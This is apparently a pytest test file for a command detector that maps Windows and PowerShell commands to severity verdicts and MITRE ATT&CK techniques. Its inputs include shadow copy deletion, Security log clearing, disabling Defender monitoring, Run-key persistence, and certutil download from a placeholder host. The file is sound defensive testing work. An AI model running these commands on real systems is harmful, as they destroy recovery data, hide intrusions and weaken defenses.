from app.detector import analyze_command


def test_shadow_copy_deletion_is_critical():
    result = analyze_command("vssadmin.exe delete shadows /all /quiet")
    assert result["verdict"] == "CRITICAL"
    assert result["mitre"] == "T1490"
    assert result["score"] >= 90


def test_log_clearing_is_flagged():
    result = analyze_command("wevtutil.exe cl Security")
    assert result["verdict"] == "CRITICAL"
    assert result["mitre"] == "T1070.001"


def test_encoded_command_is_high_risk():
    result = analyze_command("powershell.exe -EncodedCommand SQBFAFgA")
    assert result["verdict"] == "HIGH"
    assert result["mitre"] == "T1027"


def test_common_read_only_command_is_not_flagged_by_current_rules():
    result = analyze_command("Get-Service | Where-Object {$_.Status -eq 'Running'}")
    assert result["verdict"] == "BENIGN"
    assert "not proof" in result["details"]


def test_empty_input_is_handled():
    assert analyze_command(" ")["score"] == 0


def test_multiple_signals_are_preserved():
    result = analyze_command("powershell.exe -w hidden -EncodedCommand AAAA")
    assert result["verdict"] == "HIGH"
    assert len(result["indicators"]) >= 2



def test_defender_realtime_protection_tampering_is_critical():
    result = analyze_command("Set-MpPreference -DisableRealtimeMonitoring $true")
    assert result["verdict"] == "CRITICAL"
    assert result["mitre"] == "T1562.001"


def test_registry_run_key_persistence_is_detected():
    result = analyze_command(
        'reg.exe add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v Updater'
    )
    assert result["verdict"] == "HIGH"
    assert result["mitre"] == "T1547.001"


def test_scheduled_task_creation_is_detected():
    result = analyze_command("schtasks.exe /create /sc minute /tn LabTask /tr notepad.exe")
    assert result["verdict"] == "HIGH"
    assert result["mitre"] == "T1053.005"


def test_certutil_remote_retrieval_is_detected():
    result = analyze_command("certutil.exe -urlcache -split -f https://example.invalid/sample")
    assert result["verdict"] == "HIGH"
    assert result["mitre"] == "T1105"



def test_shadow_storage_resize_is_critical():
    result = analyze_command("vssadmin.exe resize shadowstorage /for=C: /on=C: /maxsize=10%")
    assert result["verdict"] == "CRITICAL"
    assert result["mitre"] == "T1490"


def test_recursive_deletion_in_pipeline_is_detected():
    result = analyze_command("Get-ChildItem C:\\Temp -Recurse | Remove-Item")
    assert result["verdict"] == "HIGH"
    assert result["mitre"] == "Review required"



def test_dynamic_execution_is_flagged_for_review():
    result = analyze_command("Invoke-Expression $scriptText")
    assert result["verdict"] == "HIGH"
    assert result["mitre"] == "T1059.001"



def test_highest_severity_rule_controls_primary_classification():
    result = analyze_command(
        "vssadmin.exe delete shadows /all /quiet; Invoke-WebRequest https://example.invalid"
    )
    assert result["score"] == 98
    assert result["verdict"] == "CRITICAL"
    assert result["category"] == "RECOVERY INHIBITION"
    assert result["mitre"] == "T1490"
    assert "remote content retrieval" in result["indicators"]
